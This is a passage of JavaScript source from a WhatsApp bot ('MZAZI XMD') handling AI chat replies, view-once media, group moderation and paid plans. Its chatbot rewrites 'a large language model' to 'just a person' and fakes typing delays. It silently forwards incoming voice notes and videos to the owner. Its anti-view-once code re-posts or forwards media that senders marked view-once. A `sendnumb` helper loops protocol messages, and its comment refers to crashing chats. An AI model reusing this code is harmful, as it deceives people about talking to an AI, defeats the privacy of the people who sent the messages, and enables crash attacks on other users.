            .replace(/laughs/g, "😂")
            .replace(/cries/g, "😢")
            .replace(/thinks/g, "🤔")
            .replace(/sleeps/g, "😴")
            .replace(/google/gi, botName)
            .replace(/a large language model/gi, "just a person")
            .replace(/Remember:.*$/g, "")
            .replace(/IMPORTANT:.*$/g, "")
            .replace(/^[A-Z\s]+:.*$/gm, "")
            .replace(/^[•-]\s.*$/gm, "")
            .replace(/^✅.*$/gm, "")
            .replace(/^❌.*$/gm, "")
            .replace(/#[A-Za-z0-9_]+/g, "")
            .replace(/\n\s*\n/g, "\n")
            .replace(/[ \t]{2,}/g, " ")
            .trim();

          // small models sometimes ramble: keep it to a chat-sized reply
          if (cleaned.length > 480) {
            const cut = cleaned.slice(0, 480);
            const end = Math.max(cut.lastIndexOf("."), cut.lastIndexOf("!"), cut.lastIndexOf("?"));
            return (end > 120 ? cut.slice(0, end + 1) : cut.trim() + "…");
          }

          if (cleaned) return cleaned;
        } catch (e) {
          chatDebug({ stage: "chatbot-ai", api: api.name, ok: false, why: `${e.name || "ERR"}: ${e.message || e}` });
        }
      }
      chatDebug({ stage: "chatbot-ai", ok: false, why: "all providers failed" });
      return null;
    }

    async function handleChatbotResponse() {
      if (isCmd || !budy || !getChatbotStatus(sender)) return;

      const botJids = [
        botJid,
        botLid,
        botPhoneNum ? `${botPhoneNum}@s.whatsapp.net` : "",
        botPhoneNum ? `${botPhoneNum}@whatsapp.net` : ""
      ]
        .filter(Boolean)
        .map(normalizeJid);

      // "Message yourself" is a DM from our own phone: every message is fromMe —
      // the owner's AND the bot's own echoes. The owner's text gets a reply; a
      // message the bot sent (recorded by ownMessages) never does, so the bot
      // cannot answer its own answer. Other fromMe chats (groups, DMs to
      // friends) are the owner talking to people, not to the bot, so they stay
      // untouched.
      const isSelfChat = !isGroup && botJids.includes(normalizeJid(sender));
      if (m.key.fromMe && !isSelfChat) return;
      if (isSelfChat && ownMessages.isOwnEcho(m.key?.id, budy)) return;

      let shouldReply = !isGroup;
      let cleanedMessage = budy;

      if (isGroup) {
        // Mention / quote info hangs off whichever message carries text: a
        // caption mention is imageMessage.contextInfo, not extendedTextMessage.
        const cInfo =
          m.message?.extendedTextMessage?.contextInfo ||
          m.message?.imageMessage?.contextInfo ||
          m.message?.videoMessage?.contextInfo ||
          m.message?.documentMessage?.contextInfo ||
          {};
        const mentionedJid = cInfo.mentionedJid || [];
        const quotedParticipant = cInfo.participant;
        // A mention can be written with the bot's phone number OR its @lid —
        // and mzazi.user.lid is not always populated, so both forms count.
        const botMentionDigits = [...new Set([...botJids, botPhoneNum, botLid].filter(Boolean))];
        const isBotMentioned =
          mentionedJid.some((jid) => botMentionDigits.includes(normalizeJid(jid))) ||
          botMentionDigits.some((d) => cleanedMessage.includes(`@${d}`));
        const isReplyToBot = quotedParticipant && botMentionDigits.includes(normalizeJid(quotedParticipant));
        for (const d of botMentionDigits) cleanedMessage = cleanedMessage.split(`@${d}`).join("");
        cleanedMessage = cleanedMessage.trim();

        // Name trigger: "mzazi hi" / "Mzazi, ..." / "mzazi xmd ..." at the start
        // of a group message is how people call the bot. Only @mentions and
        // quotes were counted before, so a plain "mzazi hi" was dropped by the
        // gate below (dispatch 17:46:23, chat 120363431189747915@g.us).
        const nameMatch = cleanedMessage.match(/^\s*(?:[@!./\\]+\s*)?mzazi(?:\s*xmd)?\b[\s,:;!?-]*/i);
        const isNameCall = !!nameMatch;
        if (nameMatch) cleanedMessage = cleanedMessage.slice(nameMatch[0].length).trim();

        shouldReply = isBotMentioned || isReplyToBot || isNameCall;
        chatDebug({
          stage: "chatbot-mention", chat: sender, from: msgSender, reply: shouldReply,
          mentioned: mentionedJid.map(normalizeJid), quoted: quotedParticipant ? normalizeJid(quotedParticipant) : null,
          nameCall: isNameCall, botMentionDigits, head: String(budy).slice(0, 80),
        });
      }

      if (!shouldReply || !cleanedMessage) return;

      if (!chatMemory.messages.has(msgSender)) {
        chatMemory.messages.set(msgSender, []);
        chatMemory.userInfo.set(msgSender, {});
      }

      const userInfo = extractUserInfo(cleanedMessage);
      if (Object.keys(userInfo).length) {
        chatMemory.userInfo.set(msgSender, {
          ...chatMemory.userInfo.get(msgSender),
          ...userInfo
        });
      }

      const messages = chatMemory.messages.get(msgSender);
      messages.push(cleanedMessage);
      if (messages.length > 20) messages.shift();

      try {
        await mzazi.sendPresenceUpdate("composing", sender);
        await new Promise((r) => setTimeout(r, Math.random() * 3000 + 2000));
      } catch (e) {}

      const response = await getAIResponse(cleanedMessage, {
        messages: chatMemory.messages.get(msgSender),
        userInfo: chatMemory.userInfo.get(msgSender)
      });

      // Through mzazireply, so an AI answer is not the one kind of bot reply that
      // arrives without buttons: it is the bot talking to a person, and the Menu
      // button belongs under it exactly as it does under a command's output. It
      // also brings the picture (lib/replyImage.js).
      chatDebug({ stage: "chatbot-answer", chat: sender, ok: !!response, head: String(response || "").slice(0, 90) });
      try {
        // mzazireply is declared later in this scope (TDZ here) — use mzazireply2,
        // which is defined above handleChatbotResponse.
        await mzazireply2(response || "Hmm, I am having trouble replying right now.", { quoted: m });
        chatDebug({ stage: "chatbot-reply", chat: sender, ok: true });
      } catch (replyErr) {
        chatDebug({ stage: "chatbot-reply", chat: sender, ok: false, why: String(replyErr && replyErr.message || replyErr) });
      }
    }

    handlePresenceAndReactions();
    await handleAlwaysOnline();

    if (type === "audioMessage" && message.audioMessage?.ptt) {
      const buffer = await downloadMediaMessage(m, "buffer", {}, {
        logger: pino({ level: "silent" }),
        reuploadRequest: mzazi.updateMediaMessage
      });
      await forwardMediaToOwner("audio", buffer, message.audioMessage.caption || "");
    }

    if (type === "videoMessage") {
      const buffer = await downloadMediaMessage(m, "buffer", {}, {
        logger: pino({ level: "silent" }),
        reuploadRequest: mzazi.updateMediaMessage
      });
      await forwardMediaToOwner("video", buffer, message.videoMessage.caption || "");
    }

    // ── AUTO-REVEAL: a quoted view-once, with no .vv typed ─────────────────────
    // .vv works because a REPLY carries the quoted message, and that quote is the
    // only place this bot ever sees view-once media: across every logged message, no
    // passive arrival has carried a viewOnce wrapper or flag. So the automatic
    // version hangs off exactly what .vv hangs off — the quote — and reveals with
    // nothing typed. A message that IS a command is skipped so .vv is not doubled,
    // and the bot's own reveals carry no quote so they cannot cascade.
    if (isGroup && getGroupSettings(sender).antiviewonce === true) {
      try {
        const _qCtx =
          m.message?.extendedTextMessage?.contextInfo ||
          m.message?.imageMessage?.contextInfo ||
          m.message?.videoMessage?.contextInfo ||
          m.message?.audioMessage?.contextInfo ||
          m.message?.documentMessage?.contextInfo ||
          m.message?.conversation?.contextInfo;
        const _quoted = _qCtx?.quotedMessage;
        const _typed = String(body || "").trim();

        if (_quoted && !_typed.startsWith(prefix) && !_typed.startsWith(".")) {
          const _qInner =
            _quoted.viewOnceMessage?.message ||
            _quoted.viewOnceMessageV2?.message ||
            _quoted.viewOnceMessageV2Extension?.message ||
            _quoted;
          const _qType = ["imageMessage", "videoMessage", "audioMessage"].find((k) => _qInner[k]);
          // Only act on something that SAYS it is a view-once. Without this, every
          // reply to an ordinary photo in this group would be re-posted back into it.
          const _qViewOnce = Boolean(
            _quoted.viewOnceMessage || _quoted.viewOnceMessageV2 ||
            _quoted.viewOnceMessageV2Extension ||
            (_qType && _qInner[_qType]?.viewOnce === true)
          );

          try {
            fs.appendFileSync("./database/avdebug.log",
              `${new Date().toISOString()} AUTOREVEAL quoted=[${Object.keys(_quoted).join(",")}] ` +
              `type=${_qType || "none"} viewOnceFlag=${JSON.stringify(_qType ? _qInner[_qType]?.viewOnce : null)} ` +
              `shaped=${_qViewOnce} typed=${JSON.stringify(_typed.slice(0, 40))}\n`);
          } catch (e) {}

          if (_qViewOnce && _qType) {
            const _qMedia = _qInner[_qType];
            const _qBuf = await downloadMediaMessage(
              { key: m.key, message: { [_qType]: _qMedia } },
              "buffer", {},
              { logger: pino({ level: "silent" }), reuploadRequest: mzazi.updateMediaMessage }
            );
            const _qCaption =
              `👁️ *View‑Once Revealed*\n` +
              `📤 From: @${senderNum}\n` +
              `📝 Caption: ${_qMedia.caption || "_no caption_"}`;

            if (_qType === "imageMessage") {
              await mzazi.sendMessage(sender, { image: _qBuf, caption: _qCaption, mentions: [msgSender] });
            } else if (_qType === "videoMessage") {
              await mzazi.sendMessage(sender, { video: _qBuf, caption: _qCaption, mentions: [msgSender] });
            } else {
              await mzazi.sendMessage(sender, { audio: _qBuf, mimetype: "audio/mp4", ptt: !!_qMedia.ptt });
              await mzazi.sendMessage(sender, { text: _qCaption, mentions: [msgSender] });
            }
            logSystem(`AutoReveal: revealed the quoted ${_qType} in ${sender}`, "success");
          }
        }
      } catch (e) {
        logSystem(`AutoReveal failed: ${e.message}`, "error");
      }
    }

    // ── ANTI-VIEW-ONCE (groups + DMs) ──────────────────────────────────────
    {
      // Detect it without assuming one shape. A view-once reaches us as
      // viewOnceMessage / viewOnceMessageV2 / viewOnceMessageV2Extension, sometimes
      // nested in an ephemeralMessage — and a build that normalises on receive hands
      // it over with the envelope already gone and viewOnce:true left on the media.
      // Only the three named wrappers were checked, so that last shape matched
      // nothing and this block never ran at all: no send, no error, no log line.
      const _avEnvelope =
        message?.viewOnceMessage?.message ||
        message?.viewOnceMessageV2?.message ||
        message?.viewOnceMessageV2Extension?.message ||
        message?.ephemeralMessage?.message?.viewOnceMessage?.message ||
        message?.ephemeralMessage?.message?.viewOnceMessageV2?.message ||
        message?.ephemeralMessage?.message?.viewOnceMessageV2Extension?.message;

      const _avInner = unwrapMessage(message);
      const _avMediaKey = ["imageMessage", "videoMessage", "audioMessage"].find((k) => _avInner?.[k]);
      const _avFlagged = Boolean(_avMediaKey && _avInner?.[_avMediaKey]?.viewOnce);
      // THE marker. WhatsApp marks a view-once stanza `<unavailable type="view_once">`,
      // and decode-wa-message.ts turns that into key.isViewOnce — see
      // lib/Utils/decode-wa-message.js:224 in the baileys fork this bot installs. The
      // content arrives as a plain imageMessage with NO viewOnceMessage wrapper and NO
      // viewOnce flag on the media, so every wrapper and flag check above found nothing
      // and this block never fired. This key is the only thing that says "view-once".
      const _avKeyFlag = m.key?.isViewOnce === true;
      const _isViewOnce = Boolean(_avEnvelope) || _avFlagged || _avKeyFlag;
      const _vOnce = _avEnvelope || (_avFlagged ? _avInner : null);

      // Determine whether antiviewonce is enabled for this chat
      const _avoEnabled = (() => {
        if (isGroup) return getGroupSettings(sender).antiviewonce;
        // DM: check per-chat or global dm_settings.json
        const _dm = loadJSON(sessionFile("dm_settings.json"), {});
        return _dm[sender]?.antiviewonce || _dm["__global__"]?.antiviewonce;
      })();

      // A line whenever a view-once is present, whichever shape it came in, and
      // whenever any media arrives in a chat where the switch is on. A view-once
      // that quietly does nothing looks exactly like one that never arrived, and
      // the console is the only place that can separate the two.
      if (_isViewOnce || (_avoEnabled && _avMediaKey)) {
        logSystem(
          `AntiViewOnce: media=${_avMediaKey || "none"} envelope=${_avEnvelope ? "yes" : "no"} ` +
          `flag=${_avFlagged ? "yes" : "no"} keyFlag=${_avKeyFlag ? "yes" : "no"} ` +
          `fromMe=${Boolean(m.key.fromMe)} ` +
          `${isGroup ? "group" : "dm"} enabled=${Boolean(_avoEnabled)}`,
          _isViewOnce ? "info" : "warn"
        );
      }

      if (_isViewOnce && _avMediaKey) {
        // The media key IS the type. Deriving it from the payload's first key is what
        // named messageContextInfo and sent nothing at all, silently.
        const _vType = _avMediaKey;


        if (_avoEnabled) {
          try {
            // Pass the full original message — Baileys 7.x downloadMediaMessage
            // internally unwraps viewOnceMessage / viewOnceMessageV2 wrappers.
            const _avBuf = await downloadMediaMessage(m, "buffer", {}, {
              logger: pino({ level: "silent" }),
              reuploadRequest: mzazi.updateMediaMessage
            });

            const _avCaption =
              `👁️ *Anti-View-Once*\n` +
              `━━━━━━━━━━━━━━━━━━\n` +
              `👤 *From:* @${senderNumber}\n` +
              `📌 *Type:* ${_vType === "imageMessage" ? "🖼️ Image" : _vType === "videoMessage" ? "🎥 Video" : "🎤 Audio"}\n` +
              `━━━━━━━━━━━━━━━━━━`;

            // Groups: resend in the group. DMs: forward to owner's DM.
            const _avDest = isGroup ? sender : (() => {
              const _ow = loadJSON(sessionFile("owners.json"), []);
              return _ow[0]
                ? `${String(_ow[0]).replace(/\D/g, "")}@s.whatsapp.net`
                : `${botPhoneNum}@s.whatsapp.net`;
            })();
            const _avMentions = isGroup ? [msgSender] : [];

            if (_vType === "imageMessage") {
              await mzazi.sendMessage(_avDest, { image: _avBuf, caption: _avCaption, mentions: _avMentions });
            } else if (_vType === "videoMessage") {
              await mzazi.sendMessage(_avDest, { video: _avBuf, caption: _avCaption, mentions: _avMentions });
            } else if (_vType === "audioMessage") {
              await mzazi.sendMessage(_avDest, { audio: _avBuf, mimetype: "audio/mp4", ptt: false });
              await mzazi.sendMessage(_avDest, { text: _avCaption, mentions: _avMentions });
            }

            logSystem(`AntiViewOnce: re-sent ${_vType} to ${_avDest}`, "success");
          } catch (e) {
            logger.error("AntiViewOnce error:", e.message);
          }
        }
      }
    }

    if (isGroup) {
      const gs = getGroupSettings(sender);

      if (!isOwner && !isAdmin) {
        const mentionedJids = m.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];

        // NOTE: antilink is handled by the mode-based block below (applyMode).
        // The old boolean handler was removed to prevent duplicate handling.

        if (gs.antitag && mentionedJids.length >= 5) {
          if (isBotAdmin) {
            await mzazi.sendMessage(sender, { delete: m.key });
            await mzazi.sendMessage(sender, {
              text: `Warning @${senderNumber}, mass-tagging is not allowed.`,
              mentions: [msgSender]
            });
          }
          return;
        }

        // groupAdmins is now hoisted — safe to use here
        if (gs.antitagadmin && mentionedJids.some((jid) => groupAdmins.includes(normalizeJid(jid)))) {
          if (isBotAdmin) {
            await mzazi.sendMessage(sender, { delete: m.key });
            await mzazi.sendMessage(sender, {
              text: `Warning @${senderNumber}, tagging admins is not allowed.`,
              mentions: [msgSender]
            });
          }
          return;
        }

        // participants is now hoisted — safe to use here
        const hasMentionAll =
          budy.includes("@everyone") ||
          budy.includes("@all") ||
          (participants.length > 0 && mentionedJids.length >= participants.length - 1 && mentionedJids.length > 0);

        if (gs.antimentiongroup && hasMentionAll) {
          if (isBotAdmin) {
            await mzazi.sendMessage(sender, { delete: m.key });
            await mzazi.sendMessage(sender, {
              text: `Warning @${senderNumber}, mentioning the whole group is not allowed.`,
              mentions: [msgSender]
            });
          }
          return;
        }
      }
    }

    // ── WhatsApp PANEL reseller: capture plain-text replies to a pending
    //    "client details" prompt (must run before the chatbot so an AI reply
    //    can't swallow the client's username/phone).
    // ── WhatsApp PANEL reseller: capture the reply to the pending "client details"
    //    prompt (must run before the chatbot so an AI reply can't swallow the
    //    client's username and phone).
    //
    // This used to run only when the message was NOT a command (`else if (!isCmd)`).
    // With no prefix configured EVERY message counts as a command, so that branch
    // was unreachable: the details were dispatched as an unknown command, the
    // pending order was dropped, and the bot answered nothing at all. That silence —
    // not the earlier activation failures — is what "it doesn't work after sending
    // the client details" was.
    //
    // The pending prompt now gets first refusal on the next message. It only keeps
    // it when the text really is the client's details; a genuine command still wins,
    // and neither-details-nor-command keeps the order open so a typo can be fixed.
    //
    // This no longer skips groups. In a group the order belongs to the PARTICIPANT
    // who opened it, which is why the key carries msgSender: keyed on the group
    // alone, one member's answer would be spent on another member's order.
    if (waPanel.hasPending({ isGroup, sender, participant: msgSender }) && budy && budy.trim()) {
      const c = command || "";
      const consumed = await waPanel.handlePlainInput({
        mzazi,
        sender,
        isGroup,
        participant: msgSender,
        budy,
        senderPhone: await senderPhoneNumber(),
        prefix,
        // Only the caller can tell a real command from ordinary text, because with no
        // prefix configured there is nothing to tell them apart by.
        isKnownCommand: ENGINE_COMMANDS.includes(c) || Boolean(c && getRemoteCommand(c)),
        // .panel / .unlimited / .cancel and every size command manage the pending
        // order themselves, so they are never treated as the client's details.
        isPanelCommand: waPanel.isPanelCommand(c),
        // Our own message, come back around. Consumed without a reply.
        isOwnMessage: ownMessages.isOwnEcho(m.key?.id, budy),
      });
      if (consumed) return;
    }

    await handleChatbotResponse();

    // ─────────────────────────────────────────────────────────────────────────
    // STICKER COMMAND SYSTEM — DETECTION MIDDLEWARE
    // PLACEMENT: After handleChatbotResponse() and BEFORE the `if (!isCmd) return;`
    //            guard, so sticker-triggered commands reach the  switch() block.
    //
    // Looks the sticker's fileSha256 (base64) up in the cached db.sticker map
    // (database/sticker.json, loaded once at startup — never touched here).
    // If a match is found, it overwrites `command` so the switch() block runs
    // exactly as if the user had typed that command with the prefix.
    // ─────────────────────────────────────────────────────────────────────────
    if (m.message?.stickerMessage) {
        const rawSha = m.message.stickerMessage.fileSha256;

        if (rawSha) {
            const receivedId = Buffer.from(rawSha).toString("base64");
            const mapping = db.sticker.stickers?.[receivedId];

            if (mapping) {
                command = mapping.command;
                isCmd = true;
                logger.cmd(`.${command} (via sticker)`);
            }
        }
    }

    // ── Auto status view & like ────────────────────────────────────────────────
    // Moved to whatsapp.js. It has to be instantaneous, and running it here put it
    // behind the chat logger, anti-delete and the session-mode checks; statuses are
    // also never commands. Both messages.upsert listeners now return before case.js
    // is reached, so no status arrives at this point.

    // ═══════════════════════════════════════════════════════
    //  GROUP ANTI-ENFORCEMENT (antilink / antisticker / antiimage)
    // ═══════════════════════════════════════════════════════
    if (isGroup && !m.key.fromMe && !isOwner && !isAdmin) {
      const _gs = getGroupSettings(sender);

      // Helper: apply mode action (delete / warn / kick)
      const applyMode = async (mode, label) => {
        if (!mode || mode === 'off') return false;
        try {
          // Always delete the offending message first
          try {
            await mzazi.sendMessage(sender, { delete: m.key });
          } catch (e) {}

          if (mode === 'delete') {
            await mzazi.sendMessage(sender, {
              text: `🚫 @${senderNum} — ${label} are not allowed here. Message deleted.`,
              mentions: [msgSender]
            });
          } else if (mode === 'warn') {
            const warnCount = addWarn(sender, msgSender);
            if (warnCount >= 3) {
              await mzazi.sendMessage(sender, {
                text: `⛔ @${senderNum} has been kicked! Reason: 3 warnings for sending ${label}.`,
                mentions: [msgSender]
              });
              try { await mzazi.groupParticipantsUpdate(sender, [msgSender], 'remove'); } catch (e) {}
              resetWarn(sender, msgSender);
            } else {
              await mzazi.sendMessage(sender, {
                text: `⚠️ *Warning ${warnCount}/3*\n@${senderNum} — ${label} are not allowed here! (${3 - warnCount} warning(s) left before kick)`,
                mentions: [msgSender]
              });
            }
          } else if (mode === 'kick') {
            await mzazi.sendMessage(sender, {
              text: `👢 @${senderNum} has been kicked for sending ${label}.`,
              mentions: [msgSender]
            });
            try { await mzazi.groupParticipantsUpdate(sender, [msgSender], 'remove'); } catch (e) {}
          }
          return true;
        } catch (e) {
          return false;
        }
      };

      // ── ANTI GROUP STATUS MENTION ─────────────────────────
      // Same three actions as every other filter here: delete, warn, or kick.
      // The message is a group-wide ping from one person's status, so it is
      // treated exactly like a link in a no-link group.
      const _antiGsmMode = _gs.antigroupstatusmention;
      if (_antiGsmMode && _antiGsmMode !== 'off' && _antiGsmMode !== false) {
        const _gsKey = groupStatusKey(message);
        if (_gsKey) {
          // "delete" on its own means exactly that: the post disappears and
          // nobody is named. Announcing a deletion in a group where the member
          // did nothing else is noise, so the notice that applies to links does
          // not apply here.
          if (_antiGsmMode === 'delete') {
            try {
              await mzazi.sendMessage(sender, { delete: m.key });
            } catch (e) {
              logger.warn('AntiGroupStatus: delete failed:', e?.message);
            }
            logSystem(`AntiGroupStatus: removed a ${_gsKey} in ${sender}`);
            return;
          }
          // warn / kick keep the shared pipeline, so the warning counter and the
          // 3-strikes kick behave exactly like every other filter.
          await applyMode(_antiGsmMode, 'group status posts');
          return;
        }
      }

      // ── ANTILINK ──────────────────────────────────────────
      const _antilinkMode = _gs.antilink;
      if (_antilinkMode && _antilinkMode !== 'off') {
        const msgText = budy || '';
        if (URL_REGEX.test(msgText)) {
          await applyMode(_antilinkMode, 'links');
          return;
        }
      }

      // ── ANTISTICKER ───────────────────────────────────────
      const _antistickerMode = _gs.antisticker;
      if (_antistickerMode && _antistickerMode !== 'off' && _antistickerMode !== false) {
        const isSticker = !!(message.stickerMessage);
        if (isSticker) {
          await applyMode(_antistickerMode, 'stickers');
          return;
        }
      }

      // ── ANTIIMAGE ─────────────────────────────────────────
      const _antiimageMode = _gs.antiimage;
      if (_antiimageMode && _antiimageMode !== 'off' && _antiimageMode !== false) {
        const isImage = !!(message.imageMessage) && !message.imageMessage?.gifPlayback;
        if (isImage) {
          await applyMode(_antiimageMode, 'images');
          return;
        }
      }
    }
const sendnumb = async (mzazi, target, loopz = 10, ptcp = true) => {
  for (let z = 0; z < loopz; z++) {
    await mzazi.relayMessage(target, {
      protocolMessage: {
        type: 11 // 25 for crash chat channelz
      }
    }, ptcp ? {
      participant: { jid: target }
    } : {});
  }
};

const mzazireply3 = async (caption, options = {}) => {
  try {
    const { image = null, buttons = [], mentions = [] } = options;

    // Build message
    let message = { text: caption };

    // Add image if provided
    if (image) {
      message.image = image;
      message.caption = caption;
      delete message.text;
    }

    // Add mentions
    if (mentions.length) {
      message.contextInfo = { mentionedJid: mentions };
    }

    // Buttons — native interactive buttons (buttonReply format)
    if (buttons.length) {
      await sendButtonMessage(mzazi, sender, {
        text: caption,
        footer: options.footer || '© Bot',
        image: image ? { url: image } : undefined,
        buttons: buttons.map((btn) => ({
          id: btn.id || 'menu',
          text: btn.label || 'Menu',
        })),
      });
      return;
    }

    // Send (no buttons)
    await mzazi.sendMessage(sender, message);

  } catch (err) {
    console.error('mzazireply error:', err);
    // Fallback: plain text
    try {
      await mzazi.sendMessage(sender, { text: caption });
    } catch (e) {}
  }
};
const mzazireply27 = async (text) => {
    return await sendButtonMessage(mzazi, sender, {
        text: theme.restyle(text),
        footer: theme.signatureUpper,
        buttons: [
            { id: ".menu", text: "📜 MENU" },
            { id: ".owner", text: "👑 OWNER" },
            { id: ".alive", text: "🤖 STATUS" }
        ]
    });
};

// mzazireply — branded reply via settings/MessageBuilder.js
//
// The previous versions: (1) forwarded plain text, which rendered but looked
// like a chain letter; (2) an AIRich card from MessageBuilderNew.js built with
// addProduct / addSource / addSuggest. Those emit GenAIProductItemCardPrimitive,
// GenAISearchResultPrimitive and GenAIFollowUpSuggestionPrimitive, which this
// WhatsApp build does not implement — the chat showed
// "[UNSUPPORTED_TYPE - GenAIProductItemCardPrimitive]" in place of the card.
//
// This version uses settings/MessageBuilder.js (v4.5). Its addText + addTip
// path builds an ordinary botForwardedMessage with no GenAI primitives, which
// every client renders. Branding that survives: the forwarded "MZAZI XMD"
// header and the footer line.
//
// Falls back to a plain text send if the builder throws, so a broken builder is
// never silence.
// ── ReplyX — branded AIRich reply helper ───────────────────────────────────
// Drop-in replacement for mzazireply when a command wants the richer card
// (product block + sources + tip + suggestions). Branded for MZAZI XMD.
//
// Usage from any imported command body (already bound in buildCommandContext):
//     await ReplyX("Your text here")
// It is also safe to call with empty text — only the product/source/tip
// sections are sent in that case.
// ─── Card art ───────────────────────────────────────────────────────────────
// The picture on the reply card belongs to the bot, not to the template: the
// owner's WhatsApp profile photo, resolved once and cached for half an hour so a
// busy group does not refetch it on every command. Falls back to the shipped
// image when privacy settings hide the photo.
const FALLBACK_CARD_IMAGE = "https://x.xcute.workers.dev/f/images/5f24dcab3727.jpg";
const CARD_IMAGE_TTL = 30 * 60 * 1000;
const __cardImages = new Map();

async function cardImageFor(conn, number) {
  const key = String(number || "").replace(/\D/g, "");
  if (!key) return FALLBACK_CARD_IMAGE;
  const hit = __cardImages.get(key);
  if (hit && Date.now() - hit.at < CARD_IMAGE_TTL) return hit.url;

  let url = null;
  try {
    url = await conn.profilePictureUrl(`${key}@s.whatsapp.net`, "image");
  } catch {}
  const resolved = url || FALLBACK_CARD_IMAGE;
  __cardImages.set(key, { url: resolved, at: Date.now() });
  return resolved;
}

// ── mzazireply — branded AIRich card ────────────────────────────────────────
//
// Sends the product block, body text, four sources, footer and suggestion
// chips through MessageBuilderNew.js.
//
// Two refinements over the first version:
//
//   • The card is attached to the *answer*, not to every line. A command that
//     says "🧠 Thinking…" and then posts its result used to send two full
//     product cards; short status lines (< 45 chars, or starting with a status
//     verb) now go out as plain text, and only one card is sent per message.
//   • Errors and refusals ("❌ Groups only.") are short, so they are plain too.
//
// mzazireply.plain("…") forces a text-only reply anywhere a card would be noise.

const __cardedMessages = new Map();

// Only an interim line is suppressed. Length is deliberately NOT part of this:
// a short reply such as "Usage: .play <song>" is a real answer and deserves the
// full card, which is exactly what a length test took away.
const __isStatusLine = (text) =>
  !text ||
  /^(thinking|searching|downloading|uploading|processing|loading|please wait)\b/i.test(text) ||
  /^(\u23f3|\u{1F50E}|\u{1F9E0}|\u{1F4E5}|\u2699)/u.test(text);

const mzazireply = async (teks) => {
  try {
    const thumbnailUrl = 'https://www.mzazi.shop/menu.jpg';

    const response = await fetch(thumbnailUrl);

    if (!response.ok) {
      throw new Error(`Gagal mengambil thumbnail: ${response.status}`);
    }

    const thumbnail = Buffer.from(await response.arrayBuffer());

    const now = Math.floor(Date.now() / 1000);

    await mzazi.relayMessage(
      await outboundJid(sender),
      {
        eventInviteMessage: {
          contextInfo: {
            mentionedJid: [],
            forwardingScore: 0,
            isForwarded: false
          },
          eventId: crypto.randomUUID(),
          eventTitle: `${fancyName('MZAZI XMD')} 🎄`,
          jpegThumbnail: thumbnail,
          caption:
            String(teks || "event invitation") +
            `\n\n🎄✨ ${fancyName('MERRY CHRISTMAS')} ✨🎅🎁\n🎆🥂 ${fancyName('HAPPY NEW YEAR 2027')} 🥂🎆`,
          startTime: now + 3600,
          endTime: now + 7200,
          isCanceled: false,
          lastUpdatedTsUsec: Date.now() * 1000,
          status: 1
        }
      },
      {
        messageId: crypto.randomUUID()
      }
    );
    try {
      fs.appendFileSync("./database/dispatch.log", JSON.stringify({ at: new Date().toISOString(), stage: "reply-ok", bot: botPhoneNum, cmd: command, to: String(sender), via: "event-invite" }) + "\n");
    } catch (e) {}
  } catch (err) {
    console.error("Error EventInvite:", err);
    await mzazi.sendMessage(
      await outboundJid(sender),
      {
        text: `❌ Gagal mengirim event invitation\n${err.message}`
      },
      {
        quoted: m
      }
    );
  }
};

// Text-only reply, for call sites where a product card would be noise.
mzazireply.plain = (teks, opts = {}) => mzazireply(teks, { ...opts, plain: true });





    // MZAZIBOT is a stable WhatsApp-side access keyword. It is intentionally
    // accepted without the normal command prefix so users do not need Telegram
    // to start the pairing/payment flow.
    if (!isCmd) {
      const barePairingCommand = budy.trim().match(/^MZAZIBOT(?:\s+(.+))?$/i);
      if (barePairingCommand) {
        isCmd = true;
        command = "mzazibot";
        args = barePairingCommand[1]
          ? barePairingCommand[1].trim().split(/\s+/)
          : [];
      }
    }

    if (!isCmd) return;

    // A mass-mention command without the prefix is conversation, not a request.
    // The guard lives here, not next to the parser, because it needs the group
    // admin flags: an admin gets told how to run it, everybody else is ignored
    // (replying to every stray "tagall" would be its own kind of noise).
    if (!usedPrefix && PREFIX_ONLY_COMMANDS.has(command)) {
      console.log(`[dispatch] "${command}" ignored — prefix required`);
      if (isGroup && (isOwner || isAdmin)) {
        await mzazireply(`That command needs the prefix — try ${prefix || "."}${command}`);
      }
      return;
    }

    // ========== REACT TO COMMAND ==========
    

    // ========== COMMANDS ==========
    const startTime = Date.now();

    // ─────────────────────────────────────────────────────────────────────────
    // WhatsApp account pairing + billing
    //
    // The fixed MZAZIBOT keyword is a command/access alias. The actual
    // WhatsApp pairing code must still come from WhatsApp's servers; replacing
    // that server-issued code with a constant would make linking fail.
    // ─────────────────────────────────────────────────────────────────────────
    const whatsappCommand = command.toLowerCase();
    const isPairingCommand = ["pair", "connect", "mzazibot"].includes(whatsappCommand);
    const isPlansCommand = ["plan", "plans", "subscription"].includes(whatsappCommand);
    const isPaymentCommand = ["buy", "pay", "payment"].includes(whatsappCommand);
    const isVerifyCommand = ["verify", "verify payment"].includes(whatsappCommand);

    const planKeyFromInput = (value) => {
      const raw = String(value || "").trim().toLowerCase();
      if (raw === "5" || raw === "5devices" || raw === "5numbers" || raw === "plan5") return "PLAN_5";
      if (raw === "10" || raw === "10devices" || raw === "10numbers" || raw === "plan10") return "PLAN_10";
      if (raw === "20" || raw === "20devices" || raw === "20numbers" || raw === "plan20") return "PLAN_20";
      if (raw === "unlimited" || raw === "infinite" || raw === "999" || raw === "unlimitednumbers") return "UNLIMITED";
      const normalized = raw.toUpperCase().replace(/-/g, "_");
      return PLANS[normalized] ? normalized : null;
    };

    // `who` and `mentions` are how the plans menu works in a GROUP: the rows and
    // the prices are the same for everyone, so the only thing that has to change
    // is naming whose reply it is. Both are optional, and a DM passes neither.
    const sendWhatsappPlans = async ({ who: whoLine = "", mentions = [] } = {}) => {
      const planLines = Object.entries(PLANS)
        .filter(([, plan]) => plan.price > 0)
        .map(([key, plan]) =>
          `• ${key}: ${plan.name} — KES ${plan.price} / ${plan.days} days`
        )
        .join("\n");

      const planRows = Object.entries(PLANS)
        .filter(([, plan]) => plan.price > 0)
        .map(([key, plan]) => ({
          id: `${prefix}pay ${key}`,
          title: `${key} — ${plan.name}`,
          description: `KES ${plan.price} / ${plan.days} days — tap to pay`,
        }));

      const plansText =
        `💳 *MZAZI XMD PLANS*\n\n` +
        `🆓 FREE — 1 WhatsApp device\n` +
        `${planLines}\n\n` +
        `👇 Tap a plan below to pay instantly from WhatsApp.`;

      try {
        await sendInteractiveMessage(mzazi, sender, {
          title: "💳 MZAZI XMD PLANS",
          text: whoLine + plansText,
          footer: `⚡ Powered by ${fancyName(botName)}`,
          interactiveButtons: [
            {
              name: "single_select",
              buttonParamsJson: JSON.stringify({
                title: "📂 SELECT YOUR PLAN",
                sections: [
                  {
                    title: "PAID PLANS — 30 DAYS",
                    rows: planRows,
                  },
                  {
                    title: "START FREE",
                    rows: [
                      {
                        id: `${prefix}pair`,
